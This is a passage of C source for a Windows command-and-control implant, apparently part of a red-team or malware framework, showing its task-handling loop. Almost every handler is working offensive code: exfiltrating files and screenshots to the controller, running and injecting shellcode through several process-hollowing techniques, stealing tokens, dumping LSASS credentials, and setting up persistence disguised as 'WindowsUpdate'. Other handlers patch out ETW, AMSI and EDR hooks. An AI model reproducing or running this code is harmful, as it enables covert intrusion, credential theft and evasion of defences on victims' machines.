                        ULONG dwBufLen = sizeof(IP_ADAPTER_INFO);
                        PIP_ADAPTER_INFO pInfo = (PIP_ADAPTER_INFO)HeapAlloc(
                            GetProcessHeap(), 0, dwBufLen);
                        if (pInfo && GetAdaptersInfo(pInfo, &dwBufLen) == ERROR_BUFFER_OVERFLOW) {
                            HeapFree(GetProcessHeap(), 0, pInfo);
                            pInfo = (PIP_ADAPTER_INFO)HeapAlloc(GetProcessHeap(), 0, dwBufLen);
                        }
                        DWORD dwCap = 65536, dwOff = 0;
                        PBYTE pOut = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwCap);
                        if (pInfo && pOut && GetAdaptersInfo(pInfo, &dwBufLen) == NO_ERROR) {
                            for (PIP_ADAPTER_INFO p = pInfo; p; p = p->Next) {
                                dwOff += sprintf((CHAR*)pOut + dwOff,
                                    "\n[%s] — %s\n", p->AdapterName, p->Description);
                                dwOff += sprintf((CHAR*)pOut + dwOff, "  MAC: ");
                                for (UINT m = 0; m < p->AddressLength; m++)
                                    dwOff += sprintf((CHAR*)pOut + dwOff,
                                        m ? ":%02X" : "%02X", (BYTE)p->Address[m]);
                                dwOff += sprintf((CHAR*)pOut + dwOff, "\n");
                                for (PIP_ADDR_STRING ip = &p->IpAddressList; ip; ip = ip->Next)
                                    if (ip->IpAddress.String[0] != '0')
                                        dwOff += sprintf((CHAR*)pOut + dwOff,
                                            "  IP:  %s  Mask: %s\n",
                                            ip->IpAddress.String, ip->IpMask.String);
                                if (p->GatewayList.IpAddress.String[0] != '0')
                                    dwOff += sprintf((CHAR*)pOut + dwOff,
                                        "  GW:  %s\n", p->GatewayList.IpAddress.String);
                            }
                        }
                        if (pInfo) HeapFree(GetProcessHeap(), 0, pInfo);
                        res->pOutput = pOut;
                        res->dwOutputLen = dwOff;
                        dwResultCount++;
                        break;
                    }

                    // ── DOWNLOAD (read file → C2) ─────────────────────
                    case TASK_DOWNLOAD: {
                        if (pTasks[i].dwArgCount > 0) {
                            HANDLE hFile = CreateFileA(pTasks[i].szArgs[0], GENERIC_READ,
                                FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
                            if (hFile != INVALID_HANDLE_VALUE) {
                                DWORD dwSize = GetFileSize(hFile, NULL);
                                PBYTE pBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwSize + 1);
                                DWORD dwRead = 0;
                                if (pBuf && ReadFile(hFile, pBuf, dwSize, &dwRead, NULL)) {
                                    res->pOutput = pBuf;
                                    res->dwOutputLen = dwRead;
                                } else {
                                    sprintf(res->szError, "download: read failed (err %lu)", GetLastError());
                                    if (pBuf) HeapFree(GetProcessHeap(), 0, pBuf);
                                }
                                CloseHandle(hFile);
                            } else {
                                sprintf(res->szError, "download: cannot open '%s' (err %lu)",
                                    pTasks[i].szArgs[0], GetLastError());
                            }
                        } else {
                            strcpy(res->szError, "download: remote path required");
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── UPLOAD (C2 → write file) ──────────────────────
                    case TASK_UPLOAD: {
                        if (pTasks[i].dwArgCount > 0 && pTasks[i].pData && pTasks[i].dwDataLen > 0) {
                            HANDLE hFile = CreateFileA(pTasks[i].szArgs[0], GENERIC_WRITE, 0,
                                NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                            if (hFile != INVALID_HANDLE_VALUE) {
                                DWORD dwWritten = 0;
                                WriteFile(hFile, pTasks[i].pData, pTasks[i].dwDataLen, &dwWritten, NULL);
                                CloseHandle(hFile);
                                CHAR szMsg[256];
                                sprintf(szMsg, "[+] Wrote %lu bytes to %s", dwWritten, pTasks[i].szArgs[0]);
                                DWORD mlen = (DWORD)strlen(szMsg);
                                res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                                memcpy(res->pOutput, szMsg, mlen);
                                res->dwOutputLen = mlen;
                            } else {
                                sprintf(res->szError, "upload: cannot create '%s' (err %lu)",
                                    pTasks[i].szArgs[0], GetLastError());
                            }
                        } else {
                            strcpy(res->szError, "upload: path and data required");
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── SCREENSHOT (GDI → BMP in memory) ─────────────
                    case TASK_SCREENSHOT: {
                        HDC hScreen = GetDC(NULL);
                        HDC hDC     = CreateCompatibleDC(hScreen);
                        int cx = GetSystemMetrics(SM_CXSCREEN);
                        int cy = GetSystemMetrics(SM_CYSCREEN);
                        HBITMAP hBmp = CreateCompatibleBitmap(hScreen, cx, cy);
                        SelectObject(hDC, hBmp);
                        BitBlt(hDC, 0, 0, cx, cy, hScreen, 0, 0, SRCCOPY);

                        BITMAPINFOHEADER bmih = {0};
                        bmih.biSize        = sizeof(BITMAPINFOHEADER);
                        bmih.biWidth       = cx;
                        bmih.biHeight      = -cy;   // top-down
                        bmih.biPlanes      = 1;
                        bmih.biBitCount    = 24;
                        bmih.biCompression = BI_RGB;
                        DWORD dwRowBytes   = ((cx * 3 + 3) & ~3);
                        DWORD dwPixelBytes = dwRowBytes * cy;
                        DWORD dwFileSize   = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + dwPixelBytes;

                        PBYTE pBmp = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwFileSize);
                        if (pBmp) {
                            BITMAPFILEHEADER bmfh = {0};
                            bmfh.bfType      = 0x4D42; // "BM"
                            bmfh.bfSize      = dwFileSize;
                            bmfh.bfOffBits   = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
                            memcpy(pBmp, &bmfh, sizeof(bmfh));
                            memcpy(pBmp + sizeof(bmfh), &bmih, sizeof(bmih));
                            GetDIBits(hDC, hBmp, 0, cy,
                                pBmp + sizeof(bmfh) + sizeof(bmih),
                                (BITMAPINFO*)&bmih, DIB_RGB_COLORS);
                            res->pOutput    = pBmp;
                            res->dwOutputLen = dwFileSize;
                        } else {
                            strcpy(res->szError, "screenshot: alloc failed");
                        }
                        DeleteObject(hBmp);
                        DeleteDC(hDC);
                        ReleaseDC(NULL, hScreen);
                        dwResultCount++;
                        break;
                    }

                    // ── SHELLCODE (local exec via indirect syscalls) ───
                    case TASK_SHELLCODE: {
                        if (pTasks[i].pData && pTasks[i].dwDataLen > 0) {
                            PBYTE pSc = (PBYTE)HeapAlloc(GetProcessHeap(), 0, pTasks[i].dwDataLen);
                            if (pSc) {
                                memcpy(pSc, pTasks[i].pData, pTasks[i].dwDataLen);
                                BOOL bOk = LocalShellcodeExecSyscall(pSc, pTasks[i].dwDataLen);
                                PCHAR msg = bOk ? "[+] Shellcode executed in-process"
                                               : "[-] Shellcode execution failed";
                                DWORD mlen = (DWORD)strlen(msg);
                                res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                                memcpy(res->pOutput, msg, mlen);
                                res->dwOutputLen = mlen;
                                HeapFree(GetProcessHeap(), 0, pSc);
                            }
                        } else {
                            strcpy(res->szError, "shellcode: no payload data");
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── INJECT (remote process / early bird APC) ──────
                    case TASK_INJECT: {
                        if (pTasks[i].pData && pTasks[i].dwDataLen > 0 && pTasks[i].dwArgCount > 0) {
                            PBYTE pSc = (PBYTE)HeapAlloc(GetProcessHeap(), 0, pTasks[i].dwDataLen);
                            if (pSc) {
                                memcpy(pSc, pTasks[i].pData, pTasks[i].dwDataLen);
                                BOOL bOk = FALSE;
                                CHAR szMsg[256] = {0};

                                // Args[1] == "hijack" → thread hijack a suspended process
                                if (pTasks[i].dwArgCount > 1 &&
                                    strcmp(pTasks[i].szArgs[1], "hijack") == 0) {
                                    bOk = ThreadHijackSuspendedInject(pSc, pTasks[i].dwDataLen,
                                            "RuntimeBroker.exe");
                                    sprintf(szMsg, bOk
                                        ? "[+] Thread hijacked into RuntimeBroker.exe"
                                        : "[-] Thread hijack failed");
                                } else if (pTasks[i].dwArgCount > 1 &&
                                    strcmp(pTasks[i].szArgs[1], "hijack-enum") == 0) {
                                    WCHAR wsTarget[256] = {0};
                                    MultiByteToWideChar(CP_UTF8, 0, pTasks[i].szArgs[0],
                                        -1, wsTarget, 256);
                                    bOk = ThreadHijackRemoteEnum(wsTarget, pSc, pTasks[i].dwDataLen);
                                    sprintf(szMsg, bOk
                                        ? "[+] Thread hijacked into %s"
                                        : "[-] Thread hijack failed (%s)", pTasks[i].szArgs[0]);
                                } else if (pTasks[i].dwArgCount > 1 &&
                                    strcmp(pTasks[i].szArgs[1], "earlybird") == 0) {
                                    bOk = EarlyBirdApcInject(pSc, pTasks[i].dwDataLen,
                                            pTasks[i].szArgs[0]);
                                    sprintf(szMsg, bOk
                                        ? "[+] Early Bird APC injected into %s"
                                        : "[-] Early Bird APC failed (%s)", pTasks[i].szArgs[0]);
                                } else if (pTasks[i].dwArgCount > 1 &&
                                    (strcmp(pTasks[i].szArgs[1], "ghost") == 0 ||
                                     strcmp(pTasks[i].szArgs[1], "ghostly") == 0 ||
                                     strcmp(pTasks[i].szArgs[1], "herpaderp") == 0 ||
                                     strcmp(pTasks[i].szArgs[1], "herpaderply") == 0)) {
                                    // PE hollowing: pData is a full PE image, args[0] is the legit host image
                                    WCHAR wsLegit[512] = {0};
                                    LPCSTR szLegit = (pTasks[i].szArgs[0][0] != '\0' &&
                                                      strcmp(pTasks[i].szArgs[0], "0") != 0)
                                                       ? pTasks[i].szArgs[0]
                                                       : "C:\\Windows\\System32\\RuntimeBroker.exe";
                                    MultiByteToWideChar(CP_UTF8, 0, szLegit, -1, wsLegit, 512);
                                    if (strcmp(pTasks[i].szArgs[1], "ghost") == 0) {
                                        bOk = GhostProcessInject(pSc, pTasks[i].dwDataLen, wsLegit);
                                        sprintf(szMsg, bOk
                                            ? "[+] Ghost process injected (%s)"
                                            : "[-] Ghost process injection failed", szLegit);
                                    } else if (strcmp(pTasks[i].szArgs[1], "ghostly") == 0) {
                                        bOk = GhostlyHollow(pSc, pTasks[i].dwDataLen, wsLegit);
                                        sprintf(szMsg, bOk
                                            ? "[+] Ghostly hollowed (%s)"
                                            : "[-] Ghostly hollowing failed", szLegit);
                                    } else if (strcmp(pTasks[i].szArgs[1], "herpaderp") == 0) {
                                        bOk = HerpaderpingProcess(pSc, pTasks[i].dwDataLen, wsLegit);
                                        sprintf(szMsg, bOk
                                            ? "[+] Herpaderping injected (%s)"
                                            : "[-] Herpaderping failed", szLegit);
                                    } else {
                                        bOk = HerpaderplyHollow(pSc, pTasks[i].dwDataLen, wsLegit);
                                        sprintf(szMsg, bOk
                                            ? "[+] Herpaderply hollowed (%s)"
                                            : "[-] Herpaderply hollowing failed", szLegit);
                                    }
                                } else {
                                    // Remote inject: try by name first, then by PID
                                    DWORD dwPID = 0; HANDLE hProc = NULL;
                                    WCHAR wsName[256] = {0};
                                    MultiByteToWideChar(CP_UTF8, 0, pTasks[i].szArgs[0],
                                        -1, wsName, 256);
                                    if (GetRemoteProcessHandle(wsName, &dwPID, &hProc) && hProc) {
                                        bOk = InjectShellcodeSyscall(hProc, pSc, pTasks[i].dwDataLen);
                                        CloseHandle(hProc);
                                        sprintf(szMsg, bOk
                                            ? "[+] Injected into %s (PID %lu)"
                                            : "[-] Injection failed (%s)", pTasks[i].szArgs[0], dwPID);
                                    } else {
                                        DWORD pid = (DWORD)atoi(pTasks[i].szArgs[0]);
                                        if (pid > 0) {
                                            hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
                                            if (hProc) {
                                                bOk = InjectShellcodeSyscall(hProc, pSc,
                                                        pTasks[i].dwDataLen);
                                                CloseHandle(hProc);
                                            }
                                        }
                                        sprintf(szMsg, bOk
                                            ? "[+] Injected into PID %s"
                                            : "[-] Inject failed: process '%s' not found",
                                            pTasks[i].szArgs[0]);
                                    }
                                }
                                DWORD mlen = (DWORD)strlen(szMsg);
                                res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                                memcpy(res->pOutput, szMsg, mlen);
                                res->dwOutputLen = mlen;
                                HeapFree(GetProcessHeap(), 0, pSc);
                            }
                        } else {
                            strcpy(res->szError, "inject: target and shellcode data required");
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── TOKEN (steal / impersonate / revert / make / info) ──
                    case TASK_TOKEN: {
                        CHAR szOut[640] = { 0 };
                        const CHAR* szSub = (pTasks[i].dwArgCount > 0)
                            ? pTasks[i].szArgs[0] : "info";

                        if (strcmp(szSub, "steal") == 0) {
                            if (pTasks[i].dwArgCount > 1) {
                                DWORD dwPid = (DWORD)atoi(pTasks[i].szArgs[1]);
                                HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, dwPid);
                                HANDLE hTok = NULL;
                                if (hProc && OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY, &hTok)) {
                                    if (g_hImpersonationToken) CloseHandle(g_hImpersonationToken);
                                    g_hImpersonationToken = NULL;
                                    if (DuplicateTokenEx(hTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                                                         TokenImpersonation, &g_hImpersonationToken)) {
                                        CHAR szUser[256] = { 0 };
                                        GetTokenUserString(g_hImpersonationToken, szUser, sizeof(szUser));
                                        snprintf(szOut, sizeof(szOut),
                                            "[+] Stolen token from PID %lu (%s)\n"
                                            "[*] Use 'token impersonate' to activate", dwPid, szUser);
                                    } else {
                                        snprintf(szOut, sizeof(szOut), "[-] DuplicateTokenEx failed (%lu)", GetLastError());
                                    }
                                    CloseHandle(hTok);
                                } else {
                                    snprintf(szOut, sizeof(szOut), "[-] OpenProcess/OpenProcessToken failed (%lu)", GetLastError());
                                }
                                if (hProc) CloseHandle(hProc);
                            } else {
                                strcpy(szOut, "Usage: token steal <pid>");
                            }
                        } else if (strcmp(szSub, "impersonate") == 0 || strcmp(szSub, "use") == 0) {
                            if (g_hImpersonationToken && ImpersonateLoggedOnUser(g_hImpersonationToken)) {
                                CHAR szUser[256] = { 0 };
                                GetTokenUserString(g_hImpersonationToken, szUser, sizeof(szUser));
                                snprintf(szOut, sizeof(szOut), "[+] Impersonating %s", szUser);
                            } else {
                                snprintf(szOut, sizeof(szOut),
                                    "[-] Impersonation failed (%lu) — steal or make a token first", GetLastError());
                            }
                        } else if (strcmp(szSub, "revert") == 0) {
                            RevertToSelf();
                            strcpy(szOut, "[+] Reverted to self");
                        } else if (strcmp(szSub, "make") == 0 && pTasks[i].dwArgCount > 3) {
                            // token make <domain> <user> <password>
                            HANDLE hTok = NULL;
                            if (LogonUserA(pTasks[i].szArgs[2], pTasks[i].szArgs[1], pTasks[i].szArgs[3],
                                           LOGON32_LOGON_INTERACTIVE, LOGON32_PROVIDER_DEFAULT, &hTok)) {
                                HANDLE hDup = NULL;
                                if (DuplicateTokenEx(hTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                                                     TokenImpersonation, &hDup)) {
                                    if (g_hImpersonationToken) CloseHandle(g_hImpersonationToken);
                                    g_hImpersonationToken = hDup;
                                    snprintf(szOut, sizeof(szOut),
                                        "[+] Token created for %s\\%s\n[*] Use 'token impersonate' to activate",
                                        pTasks[i].szArgs[1], pTasks[i].szArgs[2]);
                                } else {
                                    snprintf(szOut, sizeof(szOut), "[-] DuplicateTokenEx failed (%lu)", GetLastError());
                                }
                                CloseHandle(hTok);
                            } else {
                                snprintf(szOut, sizeof(szOut), "[-] LogonUser failed (%lu)", GetLastError());
                            }
                        } else {
                            HANDLE hTok = NULL;
                            CHAR szUser[256] = { 0 };
                            if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &hTok))
                                OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hTok);
                            if (hTok) {
                                GetTokenUserString(hTok, szUser, sizeof(szUser));
                                CloseHandle(hTok);
                            }
                            snprintf(szOut, sizeof(szOut),
                                "Current user: %s\nStored token: %s\n"
                                "Usage: token steal <pid> | impersonate | revert | make <domain> <user> <pass> | info",
                                szUser[0] ? szUser : "unknown",
                                g_hImpersonationToken ? "yes" : "no");
                        }

                        DWORD mlen = (DWORD)strlen(szOut);
                        res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                        if (res->pOutput) {
                            memcpy(res->pOutput, szOut, mlen);
                            res->dwOutputLen = mlen;
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── CREDS (LSASS dump: handle dup + fork + MiniDump) ──
                    case TASK_CREDS: {
                        DWORD dwPid = 0;
                        CHAR  szPath[MAX_PATH] = {0};
                        CHAR  szMsg[512] = {0};

                        if (pTasks[i].dwArgCount > 0 && pTasks[i].szArgs[0][0] != '\0') {
                            strncpy(szPath, pTasks[i].szArgs[0], MAX_PATH - 1);
                            szPath[MAX_PATH - 1] = '\0';
                        } else {
                            sprintf(szPath, "C:\\Users\\Public\\lsass_%lu.dmp",
                                    (unsigned long)GetCurrentProcessId());
                        }

                        if (!FindLsassPid(&dwPid)) {
                            strcpy(res->szError, "lsass: process not found");
                        } else if (DumpLsassViaMiniDump(dwPid, szPath)) {
                            sprintf(szMsg, "[+] LSASS dumped to %s", szPath);
                        } else {
                            strcpy(szMsg, "[-] LSASS dump failed (run elevated)");
                        }

                        if (szMsg[0]) {
                            DWORD mlen = (DWORD)strlen(szMsg);
                            res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                            if (res->pOutput) {
                                memcpy(res->pOutput, szMsg, mlen);
                                res->dwOutputLen = mlen;
                            }
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── PERSIST (registry run key + startup folder) ───
                    case TASK_PERSIST: {
                        CHAR szExe[MAX_PATH] = {0};
                        GetModuleFileNameA(NULL, szExe, MAX_PATH);
                        PCHAR szMethod = (pTasks[i].dwArgCount > 0)
                            ? pTasks[i].szArgs[0] : "registry";
                        BOOL bOk = FALSE;
                        CHAR szMsg[512] = {0};

                        if (strcmp(szMethod, "registry") == 0 || strcmp(szMethod, "run") == 0) {
                            HKEY hKey;
                            if (RegOpenKeyExA(HKEY_CURRENT_USER,
                                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                                0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                                if (RegSetValueExA(hKey, "WindowsUpdate", 0, REG_SZ,
                                    (BYTE*)szExe, (DWORD)strlen(szExe) + 1) == ERROR_SUCCESS) {
                                    bOk = TRUE;
                                    sprintf(szMsg, "[+] Registry Run key set:\n"
                                        "    HKCU\\Software\\Microsoft\\Windows\\"
                                        "CurrentVersion\\Run\\WindowsUpdate\n    = %s", szExe);
                                }
                                RegCloseKey(hKey);
                            }
                        } else if (strcmp(szMethod, "startup") == 0) {
                            CHAR szStartup[MAX_PATH] = {0};
                            SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, szStartup);
                            CHAR szDest[MAX_PATH] = {0};
                            sprintf(szDest, "%s\\WindowsUpdate.exe", szStartup);
                            if (CopyFileA(szExe, szDest, FALSE)) {
                                bOk = TRUE;
                                sprintf(szMsg, "[+] Copied to startup folder:\n    %s", szDest);
                            }
                        } else if (strcmp(szMethod, "schtask") == 0 || strcmp(szMethod, "scheduled") == 0) {
                            CHAR szCmd[MAX_PATH * 2 + 160] = { 0 };
                            sprintf(szCmd, "schtasks.exe /Create /F /SC ONLOGON /RL LIMITED "
                                    "/TN \"WindowsUpdateTask\" /TR \"\\\"%s\\\"\"", szExe);
                            STARTUPINFOA psi = { .cb = sizeof(STARTUPINFOA) };
                            psi.dwFlags = STARTF_USESHOWWINDOW;
                            psi.wShowWindow = SW_HIDE;
                            PROCESS_INFORMATION ppi = { 0 };
                            if (CreateProcessA(NULL, szCmd, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                                               NULL, NULL, &psi, &ppi)) {
                                WaitForSingleObject(ppi.hProcess, 15000);
                                DWORD dwExit = 1;
                                GetExitCodeProcess(ppi.hProcess, &dwExit);
                                CloseHandle(ppi.hProcess);
                                CloseHandle(ppi.hThread);
                                if (dwExit == 0) {
                                    bOk = TRUE;
                                    sprintf(szMsg, "[+] Scheduled task 'WindowsUpdateTask' created (ONLOGON):\n    %s", szExe);
                                }
                            }
                        } else if (strcmp(szMethod, "logonscript") == 0) {
                            HKEY hKey;
                            if (RegOpenKeyExA(HKEY_CURRENT_USER, "Environment", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                                if (RegSetValueExA(hKey, "UserInitMprLogonScript", 0, REG_SZ,
                                                   (BYTE*)szExe, (DWORD)strlen(szExe) + 1) == ERROR_SUCCESS) {
                                    bOk = TRUE;
                                    sprintf(szMsg, "[+] Logon script persistence set:\n"
                                            "    HKCU\\Environment\\UserInitMprLogonScript = %s", szExe);
                                }
                                RegCloseKey(hKey);
                            }
                        } else if (strcmp(szMethod, "service") == 0) {
                            // sc.exe create WindowsUpdateSvc binPath= "\"<exe>\"" start= auto
                            CHAR szCmd[MAX_PATH * 2 + 200] = { 0 };
                            sprintf(szCmd, "sc.exe create WindowsUpdateSvc binPath= \"\\\"%s\\\"\" start= auto", szExe);
                            STARTUPINFOA psi = { .cb = sizeof(STARTUPINFOA) };
                            psi.dwFlags = STARTF_USESHOWWINDOW;
                            psi.wShowWindow = SW_HIDE;
                            PROCESS_INFORMATION ppi = { 0 };
                            if (CreateProcessA(NULL, szCmd, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                                               NULL, NULL, &psi, &ppi)) {
                                WaitForSingleObject(ppi.hProcess, 15000);
                                DWORD dwExit = 1;
                                GetExitCodeProcess(ppi.hProcess, &dwExit);
                                CloseHandle(ppi.hProcess);
                                CloseHandle(ppi.hThread);
                                if (dwExit == 0) {
                                    bOk = TRUE;
                                    sprintf(szMsg, "[+] Windows service 'WindowsUpdateSvc' created (auto-start):\n    %s\n"
                                            "[*] Requires administrator rights to start", szExe);
                                }
                            }
                        }

                        if (!bOk && szMsg[0] == '\0')
                            sprintf(szMsg, "[-] Persist failed (method: %s, err %lu)",
                                szMethod, GetLastError());
                        else if (!bOk)
                            strcat(szMsg, " (failed)");

                        DWORD mlen = (DWORD)strlen(szMsg);
                        res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                        memcpy(res->pOutput, szMsg, mlen);
                        res->dwOutputLen = mlen;
                        dwResultCount++;
                        break;
                    }

                    // ── SLEEP ────────────────────────────────────────
                    case TASK_SLEEP:
                        if (pTasks[i].dwArgCount > 0) {
                            session.dwSleepMs = (DWORD)(atoi(pTasks[i].szArgs[0]) * 1000);
                            if (pTasks[i].dwArgCount > 1)
                                session.dwJitterPct = (DWORD)atoi(pTasks[i].szArgs[1]);
                        }
                        res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, 3);
                        if (res->pOutput) { memcpy(res->pOutput, "ok", 2); res->dwOutputLen = 2; }
                        dwResultCount++;
                        break;

                    // ── KILL ─────────────────────────────────────────
                    case TASK_KILL:
                        TransportCleanup();
                        return;

                    // ── SYSINFO ──────────────────────────────────────
                    case TASK_SYSINFO: {
                        CHAR szInfo[1024];
                        CHAR szH[256]={0}, szU[256]={0}, szO[32]={0};
                        CHAR szA[16]={0}, szP[MAX_PATH]={0}, szI[64]={0};
                        DWORD pid = 0;
                        CollectSysInfo(szH, szU, szO, szA, &pid, szP, szI);
                        DWORD len = (DWORD)sprintf(szInfo,
                            "%s\n%s\n%s\n%s\n%lu\n%s\n%s",
                            szH, szU, szO, szA, pid, szP, szI);
                        res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, len + 1);
                        memcpy(res->pOutput, szInfo, len);
                        res->dwOutputLen = len;
                        dwResultCount++;
                        break;
                    }

                    // ── EVASION ──────────────────────────────────────
                    case TASK_EVASION: {
                        BOOL bOk = RunAllEvasion();
                        DWORD dwMask = DetectEdr();
                        CHAR szMsg[160];
                        sprintf(szMsg, bOk
                            ? "[+] Evasion: NTDLL unhooked, ETW patched, AMSI patched (EDR mask 0x%lX)"
                            : "[-] Evasion: partial failure (EDR mask 0x%lX)", dwMask);
                        DWORD mlen = (DWORD)strlen(szMsg);
                        res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, mlen + 1);
                        memcpy(res->pOutput, szMsg, mlen);
                        res->dwOutputLen = mlen;
                        dwResultCount++;
                        break;
                    }

                    default:
                        sprintf(res->szError, "unsupported task type: %d", pTasks[i].bType);
                        dwResultCount++;
                        break;
                }
            }

            if (pTasks)
                HeapFree(GetProcessHeap(), 0, pTasks);
        } else {
            dwCheckInFails++;
            if (dwCheckInFails >= 3) {
                // Session is likely stale (e.g. the C2 restarted and no longer
                // knows our session key): clear it and register again.
                IMPLANT_PRINT("[!] %lu check-ins failed - re-registering\n", dwCheckInFails);
                TransportCleanup();
                memset(&session, 0, sizeof(session));
                if (!TransportInit(pConfig)) return;
                while (!TransportRegister(&session)) {
                    if (KillDateExpired(pConfig->szKillDate)) {
                        TransportCleanup();
                        return;
                    }
                    SleepWithJitter(pConfig->dwSleepMs, pConfig->dwJitterPct);
                }
                dwCheckInFails = 0;
            }
        }

        // Wider beacon jitter while an EDR/AV is resident
        DWORD dwJitter = session.dwJitterPct;
        if (GetEdrMask() && dwJitter < 35) dwJitter = 35;
        SleepWithJitter(session.dwSleepMs, dwJitter);
    }

    TransportCleanup();
}
